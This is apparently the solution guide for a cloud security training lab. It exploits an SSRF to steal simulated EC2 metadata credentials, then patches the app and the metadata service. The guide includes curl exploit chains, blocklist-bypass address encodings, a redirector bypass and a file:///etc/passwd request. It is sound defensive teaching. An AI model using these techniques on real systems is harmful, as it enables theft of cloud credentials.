# Solution — Lab 13b SSRF → IMDS → stolen cloud credentials

> **Spoiler warning.** This is the full exploit chain and both patches. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 40–60 minutes. **Where to run it:** any Linux or macOS shell with Python 3 and `curl`. You'll start small servers on `127.0.0.1` ports 20131 (fake IMDS), 20132 (the web app) and 20133 (an optional redirector). All commands run from the lab directory:
> `cd modules/13-cloud-security/labs/imds-ssrf`
>
> In this lab `127.0.0.1:20131` **stands in for** `169.254.169.254:80`, the real EC2 metadata address.

---

## 1. The bug in one paragraph

`vulnerable/app.py` is a "webhook tester": `GET /fetch?url=...` makes the server fetch any URL and return the body. Line 101 is the hole: `urllib.request.urlopen(req, timeout=3)` with a fully attacker-controlled URL, which also follows redirects, and lines 93–97 let the attacker pick the HTTP method and add arbitrary headers. Because the request comes *from the server*, it can reach addresses the attacker can't: in particular the instance metadata service, which in IMDSv1 mode (`vulnerable/imds_server.py`) hands the instance role's temporary AWS credentials to anyone who sends a plain `GET`. That is the core of the 2019 Capital One breach: SSRF → `169.254.169.254/latest/meta-data/iam/security-credentials/<role>` → `AccessKeyId`/`SecretAccessKey`/`Token` → used from the attacker's laptop.

## 2. Background you need

- **SSRF (server-side request forgery):** you make a server send a request for you. The server sits inside the network, so it can reach internal-only things (metadata services, admin panels, Redis, the kubelet).
- **IMDS:** every EC2 instance can query `http://169.254.169.254` (link-local, unreachable from outside) for metadata. Under `iam/security-credentials/<role>` it serves short-lived credentials for the instance's IAM role. Those credentials work from **anywhere** until they expire.
- **IMDSv1 vs v2.** v1 is plain GETs. v2 requires a session: `PUT /latest/api/token` with header `X-aws-ec2-metadata-token-ttl-seconds`, then every GET must carry `X-aws-ec2-metadata-token: <token>`. A `PUT` with `X-Forwarded-For` is refused. The token response is sent with IP TTL = **hop limit** (default 1 on new instances), so a caller one extra hop away (a container on a bridge network) never receives it.
- **Why URL blocklists fail:** `127.0.0.1`, `localhost`, `2130706433` (decimal), `0x7f000001` (hex), `127.1` (short form), `[::ffff:127.0.0.1]` (IPv4-mapped IPv6), a DNS name you control, or a 302 redirect all reach the same address. You must validate the **resolved IP** and connect to that IP.

Module README: [§5 The instance metadata service (IMDS), SSRF, and the Capital One breach](../../README.md#5-the-instance-metadata-service-imds-ssrf-and-the-capital-one-breach), including Patch 1 (IMDSv2) and Patch 2 (egress filter). SSRF in general: Module 10.

```
 attacker ──► /fetch?url=http://169.254.169.254/... ──► app (on EC2, in a container)
                                                         │ server-side GET (+X-Sim-Hops: 2)
                                                         ▼
                                                        IMDS ──► role credentials
 attacker ◄──────────────── response body ◄──────────────┘
```

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable pair

Terminal 1 (from the lab directory):

```bash
python3 vulnerable/imds_server.py 20131 &
IMDS_PID=$!
python3 vulnerable/app.py 20132 &
APP_PID=$!
sleep 1
```

Both servers log each request to stderr (`[imds-v1] ...`, `[app] ...`). That's useful: you'll see the server-side requests appear in the IMDS log even though *you* only talked to the app.

### Step 2 — Walk the metadata tree through the SSRF

```bash
B='http://127.0.0.1:20132/fetch?url='
curl -s "${B}http://127.0.0.1:20131/latest/meta-data/"
```

```
ami-id
hostname
iam/
instance-id
local-ipv4
```

```bash
curl -s "${B}http://127.0.0.1:20131/latest/meta-data/iam/"
curl -s "${B}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/"; echo
```

```
info
security-credentials/
webapp-prod-role
```

The role name is `webapp-prod-role`. Now request its credentials:

```bash
curl -s "${B}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/webapp-prod-role"; echo
```

```
{
  "Code": "Success",
  "LastUpdated": "2026-12-23T20:28:26Z",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIAQEXAMPLELABKEY01",
  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYLABSECRET",
  "Token": "IQoJb3JpZ2luX2VjEXAMPLE//session-token-for-the-lab",
  "Expiration": "2026-12-24T02:28:26Z"
}
```

(Your timestamps will differ.) **What it means:** `ASIA...` is the prefix of a *temporary* (STS) access key. With these three values an attacker runs `export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...` on their own machine and has everything `webapp-prod-role` can do, for up to 6 hours, and the instance refreshes them before they expire.

The IMDS log shows each of your requests arriving *from the app*, not from you:

```
[imds-v1] "GET /latest/meta-data/ HTTP/1.1" 200 -
[imds-v1] "GET /latest/meta-data/iam/ HTTP/1.1" 200 -
[imds-v1] "GET /latest/meta-data/iam/security-credentials/ HTTP/1.1" 200 -
[imds-v1] "GET /latest/meta-data/iam/security-credentials/webapp-prod-role HTTP/1.1" 200 -
```

### Step 3 — Run the exploit script

```bash
python3 exploit/steal_creds.py http://127.0.0.1:20132 20131; echo "rc=$?"
```

```
[+] IMDSv1 GET via http://127.0.0.1:20131
    AccessKeyId     = ASIAQEXAMPLELABKEY01
    SecretAccessKey = wJalrX...
    next: export AWS_ACCESS_KEY_ID/SECRET/SESSION_TOKEN and run `aws sts get-caller-identity`, `aws s3 ls` from the attacker's machine
EXPLOIT SUCCEEDED
rc=0
```

The first route (plain IMDSv1 GET on `127.0.0.1`) works, so the script stops there. Stop the IMDS (keep the app running):

```bash
kill $IMDS_PID
```

### Step 4 — Vulnerable app + patched IMDS (IMDSv2, hop limit 1)

```bash
python3 patched/imds_server.py 20131 &
IMDS_PID=$!
sleep 1
curl -s "${B}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/"; echo
```

```
upstream returned 401
```

**Reason 1: no token.** A GET without `X-aws-ec2-metadata-token` gets 401. A URL-only SSRF stops here.

But this app lets the attacker choose the method and headers, so try the token handshake through the SSRF:

```bash
curl -s -G "http://127.0.0.1:20132/fetch" \
  --data-urlencode "url=http://127.0.0.1:20131/latest/api/token" \
  --data-urlencode "method=PUT" \
  --data-urlencode "header=X-aws-ec2-metadata-token-ttl-seconds: 21600"; echo
```

```
fetch failed: RemoteDisconnected('Remote end closed connection without response')
```

and the IMDS log says:

```
[imds-v2] dropping response: 2 hops > hop limit 1
```

**Reason 2: hop limit.** The app runs "in a container", one network hop further from the IMDS than the host. The app stamps `X-Sim-Hops: 2` on its outbound requests (we can't set IP TTLs on loopback, so the lab models it with a header). The IMDS sees 2 > 1 and drops the response, like a packet whose TTL expired.

Compare with requests made directly from the "host" (1 hop: no `X-Sim-Hops` header, so it defaults to 1):

```bash
curl -s -X PUT -H "X-aws-ec2-metadata-token-ttl-seconds: 60" http://127.0.0.1:20131/latest/api/token; echo
curl -s -X PUT -H "X-aws-ec2-metadata-token-ttl-seconds: 60" -H "X-Forwarded-For: 1.2.3.4" http://127.0.0.1:20131/latest/api/token; echo
curl -s -X PUT http://127.0.0.1:20131/latest/api/token; echo
```

```
F4Hvi6UInjPxUQK2h2MCpXRSvhV2-3cjig3Xd9gfycw
Forbidden
Bad Request
```

A local process gets a token (yours will be a different random string). A request carrying `X-Forwarded-For` (i.e. one that came through a proxy) gets 403. A PUT without the TTL header gets 400.

```bash
python3 exploit/steal_creds.py http://127.0.0.1:20132 20131; echo "rc=$?"
```

```
[-] v1 via http://127.0.0.1:20131: role listing -> 502 'upstream returned 401'
[-] v2 token PUT via http://127.0.0.1:20131: 502 "fetch failed: RemoteDisconnected('Remote end closed connection without"
[-] v1 via http://localhost:20131: role listing -> 502 'upstream returned 401'
[-] v2 token PUT via http://localhost:20131: 502 "fetch failed: RemoteDisconnected('Remote end closed connection without"
...
[-] v1 via http://127.1:20131: role listing -> 502 'upstream returned 401'
[-] v2 token PUT via http://127.1:20131: 502 "fetch failed: RemoteDisconnected('Remote end closed connection without"
EXPLOIT FAILED
rc=1
```

```
 app (2 hops) ──PUT /latest/api/token──►  IMDSv2: hops 2 > limit 1 → no response
 app (2 hops) ──GET .../security-credentials/──► IMDSv2: no token → 401
```

### Step 5 — Hop limit 2: why "1" matters

```bash
kill $IMDS_PID
python3 patched/imds_server.py 20131 2 &
IMDS_PID=$!
sleep 1
python3 exploit/steal_creds.py http://127.0.0.1:20132 20131; echo "rc=$?"
kill $IMDS_PID $APP_PID
```

```
[-] v1 via http://127.0.0.1:20131: role listing -> 502 'upstream returned 401'
[+] IMDSv2 token via SSRF PUT via http://127.0.0.1:20131
    AccessKeyId     = ASIAQEXAMPLELABKEY01
    SecretAccessKey = wJalrX...
    next: export AWS_ACCESS_KEY_ID/SECRET/SESSION_TOKEN and run `aws sts get-caller-identity`, `aws s3 ls` from the attacker's machine
EXPLOIT SUCCEEDED
rc=0
```

IMDSv2 is enforced (v1 got 401), but the attacker still wins: this SSRF can send a `PUT` with a custom header, and with hop limit 2 the token response reaches the container. Lesson: **IMDSv2 stops URL-only SSRF; the hop limit stops container-originated SSRF; neither stops an SSRF that can set methods and headers from a process on the host network, or RCE.** That's why the app-layer patch is needed too.

### Step 6 — Patched app + vulnerable IMDS (the egress filter on its own)

```bash
python3 vulnerable/imds_server.py 20131 &
IMDS_PID=$!
python3 patched/app.py 20132 &
APP_PID=$!
sleep 1
for h in localhost 2130706433 0x7f000001 127.1 '[::ffff:127.0.0.1]' 169.254.169.254 '[::1]'; do
  echo "-- $h"; curl -s -g "http://127.0.0.1:20132/fetch?url=http://$h:20131/latest/meta-data/"
done
echo "-- file scheme"; curl -s "http://127.0.0.1:20132/fetch?url=file:///etc/passwd"
echo "-- PUT";         curl -s "http://127.0.0.1:20132/fetch?url=http://example.com/&method=PUT"
```

```
-- localhost
blocked: destination 127.0.0.1 is internal
-- 2130706433
blocked: destination 127.0.0.1 is internal
-- 0x7f000001
blocked: destination 127.0.0.1 is internal
-- 127.1
blocked: destination 127.0.0.1 is internal
-- [::ffff:127.0.0.1]
blocked: destination ::ffff:127.0.0.1 is internal
-- 169.254.169.254
blocked: destination 169.254.169.254 is internal
-- [::1]
blocked: destination ::1 is internal
-- file scheme
blocked: scheme 'file' not allowed
-- PUT
only plain GET is supported
```

Every encoding is normalised by `getaddrinfo` to the same IP before the check, so string tricks don't help. (`curl -g` stops curl from treating the `[...]` brackets as a glob.)

```bash
python3 exploit/steal_creds.py http://127.0.0.1:20132 20131; echo "rc=$?"
```

```
[-] v1 via http://127.0.0.1:20131: role listing -> 403 'blocked: destination 127.0.0.1 is internal'
[-] v2 token PUT via http://127.0.0.1:20131: 400 'only plain GET is supported'
...
[-] v1 via http://[::ffff:127.0.0.1]:20131: role listing -> 403 'blocked: destination ::ffff:127.0.0.1 is internal'
...
EXPLOIT FAILED
rc=1
```

### Step 7 — The redirect bypass

Write a tiny redirector in a temp directory and run it on port 20133. Every GET is answered with `302 Location: http://127.0.0.1:20131<same path>`:

```bash
T=$(mktemp -d)
cat > "$T/redir.py" <<'EOF'
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header("Location", "http://127.0.0.1:20131" + self.path)
        self.end_headers()
    def log_message(self, *a): pass
HTTPServer(("127.0.0.1", int(sys.argv[1])), H).serve_forever()
EOF
python3 "$T/redir.py" 20133 &
REDIR_PID=$!
sleep 1
```

Against the **vulnerable** app (restart it in place of the patched one):

```bash
kill $APP_PID; python3 vulnerable/app.py 20132 & APP_PID=$!; sleep 1
curl -s "http://127.0.0.1:20132/fetch?url=http://127.0.0.1:20133/latest/meta-data/iam/security-credentials/"; echo
```

```
webapp-prod-role
```

`urlopen` followed the 302 to the metadata service. In real life the redirector is on the internet (`http://attacker.example/x`), so a filter that only checks the *first* URL passes it.

Against the **patched** app:

```bash
kill $APP_PID; python3 patched/app.py 20132 & APP_PID=$!; sleep 1
curl -s "http://127.0.0.1:20132/fetch?url=http://127.0.0.1:20133/latest/meta-data/iam/security-credentials/"
kill $REDIR_PID $IMDS_PID $APP_PID
```

```
blocked: destination 127.0.0.1 is internal
```

Note *why* it's blocked here. `safe_get` runs its checks in order: scheme, then resolve, then IP check, then connect, then status check. In this all-on-localhost lab the redirector itself is on `127.0.0.1`, so the **IP check** rejects the *first* URL and the patched app never opens a connection to port 20133. It never sees the 302, so the redirect rule never gets a chance to run. On a real network, with the redirector on a public IP, the IP check would pass, `safe_get` would connect and receive `302 Location: http://169.254.169.254/...`, and then the **redirect rule** would fire: `if 300 <= r.status < 400: raise Blocked("redirects are not followed")`. You need both rules. The IP check only validates the URL it was given, and the redirect rule stops the server from being sent on to an address that was never checked. (Stretch goal 1 asks you to prove the redirect rule matters by putting the redirector on a non-loopback address and temporarily disabling the rule.)

Make sure nothing is left running:

```bash
pgrep -af "imds_server.py|app.py|redir.py"
```

## 4. The exploit, explained line by line

```python
HOSTS = ["127.0.0.1", "localhost", "2130706433", "0x7f000001", "[::ffff:127.0.0.1]", "127.1"]
```
Six spellings of the same loopback address, to defeat a naive string blocklist. Against real AWS the list would be spellings of `169.254.169.254` (`2852039166`, `0xA9FEA9FE`, `[::ffff:a9fe:a9fe]`, ...).

```python
def ssrf(url, method="GET", headers=()):
    qs = [("url", url), ("method", method)] + [("header", h) for h in headers]
    with urllib.request.urlopen(f"{app}/fetch?{urllib.parse.urlencode(qs)}", timeout=10) as r: ...
```
Every request the attacker makes goes through the app's `/fetch`. The attacker never talks to the IMDS directly — they can't; it's only reachable from the instance.

```python
def try_creds(base, extra_headers=()):
    code, role = ssrf(f"{base}/latest/meta-data/iam/security-credentials/", headers=extra_headers)
    ...
    code, body = ssrf(f"{base}/latest/meta-data/iam/security-credentials/{role.strip()}", ...)
    c = json.loads(body)
    if c.get("AccessKeyId", "").startswith("ASIA"): return c, "ok"
```
Two steps: list the role name, then fetch its credential document. Success = a JSON document with a temporary key.

```python
creds, why = try_creds(base)                        # 1. IMDSv1: plain GET
...
code, tok = ssrf(f"{base}/latest/api/token", "PUT", ["X-aws-ec2-metadata-token-ttl-seconds: 21600"])
if code == 200 and tok.strip():
    creds, why = try_creds(base, [f"X-aws-ec2-metadata-token: {tok.strip()}"])   # 2. IMDSv2
```
Route 2 is the IMDSv2 handshake performed *through* the SSRF, which only works because this app lets the attacker set method and headers. It's what succeeds in Step 5.

## 5. The fix, explained

### Patch 1 — IMDS: `patched/imds_server.py` (platform layer)

```
 vulnerable/imds_server.py              patched/imds_server.py
 ─────────────────────────────────      ────────────────────────────────────────────────────
 do_GET: serve TREE[path]               do_PUT /latest/api/token:
                                          X-Forwarded-For present      → 403
                                          TTL header missing/invalid   → 400
                                          X-Sim-Hops > HOP_LIMIT (1)   → drop (no response)
                                          else issue random token with expiry
                                        do_GET:
                                          no/expired token             → 401
                                          X-Sim-Hops > HOP_LIMIT       → drop
                                          else serve TREE[path]
```

On real AWS: `aws ec2 modify-instance-metadata-options --instance-id i-... --http-tokens required --http-put-response-hop-limit 1`.

### Patch 2 — app: `patched/app.py` (application layer)

```diff
-        method = q.get("method", ["GET"])[0].upper()
-        headers = {"X-Sim-Hops": SIM_HOPS}
-        for h in q.get("header", []): ...
-        req = urllib.request.Request(url, data=data, method=method, headers=headers)
-        with urllib.request.urlopen(req, timeout=3) as r:          # VULN: any URL, follows redirects
+        if q.get("method", ["GET"])[0].upper() != "GET" or q.get("header"):
+            return self._out(400, b"only plain GET is supported\n")
+        return self._out(200, safe_get(q.get("url", [""])[0]))
```

and `safe_get()`:

```python
if u.scheme not in ("http", "https"): raise Blocked(...)                      # (a) scheme allowlist
infos = socket.getaddrinfo(u.hostname, port, proto=socket.IPPROTO_TCP)       # (b) resolve ONCE
addrs = {ipaddress.ip_address(i[4][0].split("%")[0]) for i in infos}
for a in addrs:
    if _bad_ip(a): raise Blocked(f"destination {a} is internal")             # (c) check EVERY address
ip = str(sorted(addrs, key=str)[0])
if u.scheme == "https":                                                       # (d) connect to the checked IP;
    conn = PinnedHTTPSConnection(u.hostname, ip, port, timeout=3)             #     TLS SNI + cert check use hostname
else:
    conn = PinnedHTTPConnection(u.hostname, ip, port, timeout=3)
conn.request("GET", path, headers={"Host": u.netloc, ...})
if 300 <= r.status < 400: raise Blocked("redirects are not followed")         # (e) no redirects
return r.read(MAX_BYTES)                                                      # (f) size cap
```

The two connection classes override only `connect()`, the method where `http.client` opens the socket:

```python
class PinnedHTTPConnection(http.client.HTTPConnection):
    def connect(self):
        self.sock = socket.create_connection((self._pinned_ip, self.port), self.timeout)

class PinnedHTTPSConnection(http.client.HTTPSConnection):
    def __init__(self, host, pinned_ip, port, timeout, context=None):
        ctx = context or ssl.create_default_context()            # CERT_REQUIRED + check_hostname=True
        super().__init__(host, port, timeout=timeout, context=ctx)  # self.host stays the HOSTNAME
        ...
    def connect(self):
        raw = socket.create_connection((self._pinned_ip, self.port), self.timeout)  # TCP -> pinned IP
        self.sock = self._ctx.wrap_socket(raw, server_hostname=self.host)           # SNI + cert -> hostname
```

```
                 TCP connect to        TLS SNI sent         certificate must match
 naive pin       93.184.216.34         (none, it's an IP)   "93.184.216.34"  -> fails for real sites
 this patch      93.184.216.34         "example.com"        "example.com"    -> works, still pinned
```

Why both halves matter: if you connect with `HTTPSConnection(ip, ...)`, Python checks the certificate against the IP, so every real `https://` URL fails with `IP address mismatch`. If you instead pass the hostname to a stock `HTTPSConnection`, it resolves the name *again* at connect time, and DNS rebinding is back. Overriding `connect()` gives you the pinned IP for TCP and the original hostname for TLS.

**Proving it.** The lab's IMDS is plain HTTP, so `test.sh` never exercises TLS. To see the HTTPS path work, run a throwaway TLS server on `127.0.0.1:20134` with a self-signed certificate for `webhook.lab.test`, and call the connection class directly. (Calling `safe_get` would block `127.0.0.1` before connecting, which is the point of the filter.) Run this from the lab directory; it needs `openssl`:

```bash
T=$(mktemp -d)
openssl req -x509 -newkey rsa:2048 -nodes -days 1 -subj "/CN=webhook.lab.test" \
  -addext "subjectAltName=DNS:webhook.lab.test" -keyout "$T/key.pem" -out "$T/cert.pem" 2>/dev/null
cat > "$T/tls_server.py" <<'EOF'
import ssl, sys
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        body = f"hello over TLS, Host={self.headers['Host']}\n".encode()
        self.send_response(200); self.send_header("Content-Length", str(len(body))); self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass
srv = HTTPServer(("127.0.0.1", int(sys.argv[1])), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain(sys.argv[2], sys.argv[3])
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
EOF
python3 "$T/tls_server.py" 20134 "$T/cert.pem" "$T/key.pem" &
TLS_PID=$!
sleep 1
cat > "$T/check.py" <<'EOF'
import http.client, ssl, sys
sys.path.insert(0, "patched")
from app import PinnedHTTPSConnection
ctx = ssl.create_default_context(cafile=sys.argv[1])   # trust the lab CA only

# Naive pin: HTTPSConnection(ip, ...) -> TLS checks the cert against "127.0.0.1"
try:
    c = http.client.HTTPSConnection("127.0.0.1", 20134, timeout=3, context=ctx)
    c.request("GET", "/", headers={"Host": "webhook.lab.test:20134"}); c.getresponse()
    print("raw-IP HTTPSConnection: OK")
except ssl.SSLCertVerificationError as e:
    print("raw-IP HTTPSConnection: FAILED:", e.verify_message)

# Fixed: TCP to the pinned IP, SNI + hostname check use webhook.lab.test
c = PinnedHTTPSConnection("webhook.lab.test", "127.0.0.1", 20134, timeout=3, context=ctx)
c.request("GET", "/", headers={"Host": "webhook.lab.test:20134"})
r = c.getresponse()
print("PinnedHTTPSConnection:", r.status, r.read().decode().strip())

# And a hostname the cert does NOT cover is still rejected
try:
    c = PinnedHTTPSConnection("evil.lab.test", "127.0.0.1", 20134, timeout=3, context=ctx)
    c.request("GET", "/"); c.getresponse()
    print("wrong hostname: OK (BAD)")
except ssl.SSLCertVerificationError as e:
    print("wrong hostname: FAILED:", e.verify_message)
EOF
python3 "$T/check.py" "$T/cert.pem"
kill $TLS_PID
```

```
raw-IP HTTPSConnection: FAILED: IP address mismatch, certificate is not valid for '127.0.0.1'.
PinnedHTTPSConnection: 200 hello over TLS, Host=webhook.lab.test:20134
wrong hostname: FAILED: Hostname mismatch, certificate is not valid for 'evil.lab.test'.
```

Line 1 is the bug a naive "connect to the IP" fix has. Line 2 is the patch: the socket went to `127.0.0.1`, but the certificate was verified for `webhook.lab.test`. Line 3 shows verification is still strict: pinning the IP did not turn certificate checking off.

| Rule | Closes |
|---|---|
| GET only, no user headers | The IMDSv2 handshake through the SSRF (Step 5). |
| `http`/`https` only | `file://`, `gopher://`, `ftp://` tricks. |
| Resolve, then check the **IP** | All encodings (`2130706433`, `0x7f000001`, `127.1`, `localhost`) and DNS names pointing inside. |
| `_bad_ip` unwraps `::ffff:a.b.c.d` | IPv4-mapped IPv6 bypass. |
| Check **all** resolved addresses | A name that resolves to one public and one private IP. |
| Connect to the validated IP, keep `Host:`, SNI and cert check on the hostname | DNS rebinding (resolve-to-check, then resolve-again-to-connect), without breaking HTTPS certificate verification. |
| No redirects | 302 to the metadata address from an external server. |

**What it still does NOT cover:**

- SSRF to *external* attacker-chosen hosts (the app is still an open fetcher — fine for a webhook tester, not for most features). Prefer an egress proxy with an allowlist.
- Only the first validated address is tried. A production fetcher would fall back to the other validated addresses (still pinned) if the first one does not answer.
- Bugs in the filter itself, and other protocols the process can speak.
- RCE on the instance: any local code can do the IMDSv2 handshake. The third layer — least privilege on the instance role, plus `aws:EC2InstanceSourceVPC` conditions and GuardDuty's `InstanceCredentialExfiltration` finding — limits what stolen credentials can do.

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== app=vulnerable imds=vulnerable (expect exploit to succeed)
[+] IMDSv1 GET via http://127.0.0.1:20131
    AccessKeyId     = ASIAQEXAMPLELABKEY01
    SecretAccessKey = wJalrX...
    next: export AWS_ACCESS_KEY_ID/SECRET/SESSION_TOKEN and run `aws sts get-caller-identity`, `aws s3 ls` from the attacker's machine
EXPLOIT SUCCEEDED
== app=vulnerable imds=patched (expect exploit to fail)
[-] v1 via http://127.0.0.1:20131: role listing -> 502 'upstream returned 401'
[-] v2 token PUT via http://127.0.0.1:20131: 502 "fetch failed: RemoteDisconnected('Remote end closed connection without"
...
EXPLOIT FAILED
== app=patched imds=vulnerable (expect exploit to fail)
[-] v1 via http://127.0.0.1:20131: role listing -> 403 'blocked: destination 127.0.0.1 is internal'
[-] v2 token PUT via http://127.0.0.1:20131: 400 'only plain GET is supported'
...
EXPLOIT FAILED
== app=patched imds=patched (expect exploit to fail)
...
EXPLOIT FAILED
PASS
rc=0
```

The four cases show **defence in depth**: each patch alone stops the exploit (cases 2 and 3), and the exploit only works when both layers are vulnerable. `test.sh` starts and kills its own servers, so stop yours first (port clash otherwise).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `OSError: [Errno 98] Address already in use` | A server from an earlier step (or `test.sh`) is still running | `pgrep -af "imds_server.py\|app.py"` then `kill <pid>` |
| `curl: (3) bad range in URL` for `[::ffff:127.0.0.1]` | curl treats `[...]` as a glob | Add `-g` (`--globoff`) |
| `[::ffff:127.0.0.1]` gives `Address family not supported` against the **vulnerable** app | IPv6 is disabled on your machine/container | Harmless: other encodings still work; the patched app blocks it before connecting anyway |
| Your manual PUT via the SSRF returns 400 from the IMDS | Header passed as `header=X-aws-...:21600` but URL-encoding mangled it | Use `curl -G --data-urlencode` as in Step 4 |
| Exploit "works" against patched IMDS | You started it with hop limit 2 | Restart with `python3 patched/imds_server.py 20131` (default limit 1) |
| Redirect test is blocked by the IP check, not the redirect rule | Redirector is on loopback | Expected in this lab (see Step 7); on a real network it hits the redirect rule |
| Token from a direct `curl -X PUT` works but SSRF doesn't | Direct curl has no `X-Sim-Hops` (counts as 1 hop); the app adds `X-Sim-Hops: 2` | That's the hop-limit simulation working |

## 8. Check your understanding

<details><summary>1. Why can't an attacker just curl <code>169.254.169.254</code> themselves?</summary>

It's a link-local address: only reachable from the instance itself. The SSRF turns the instance's web app into the attacker's client inside that network boundary.
</details>

<details><summary>2. Name the three separate things IMDSv2 requires that a typical URL-only SSRF can't do.</summary>

A `PUT` request, a custom header (`X-aws-ec2-metadata-token-ttl-seconds`) on that PUT, and a second custom header (`X-aws-ec2-metadata-token`) on every GET. Plus: the PUT must not carry `X-Forwarded-For`, and the response must arrive within the hop limit.
</details>

<details><summary>3. In Step 5 the IMDS enforced v2, yet the exploit succeeded. What two properties of this setup made that possible?</summary>

The SSRF lets the attacker set method and headers, and the hop limit was 2, so the token response reached the containerised app. With hop limit 1, or an SSRF that can't set headers, it fails.
</details>

<details><summary>4. Why does the patched app connect to the IP it validated instead of passing the hostname to an HTTP library?</summary>

Because the library would resolve the name again. An attacker-controlled DNS server can answer the first lookup with a public IP (passes the check) and the second with `169.254.169.254` (DNS rebinding). Connecting to the already-validated IP removes the time-of-check/time-of-use gap.
</details>

<details><summary>5. Both patches are deployed. What is still worth doing on the IAM side, and why?</summary>

Least privilege on the instance role (Capital One's role could read 700+ buckets), and conditions/SCPs using `aws:EC2InstanceSourceVPC` / `aws:EC2InstanceSourcePrivateIPv4` so instance credentials don't work outside your VPC, plus GuardDuty's exfiltration findings. Any remaining bug (RCE, a filter bypass) then yields far less.
</details>
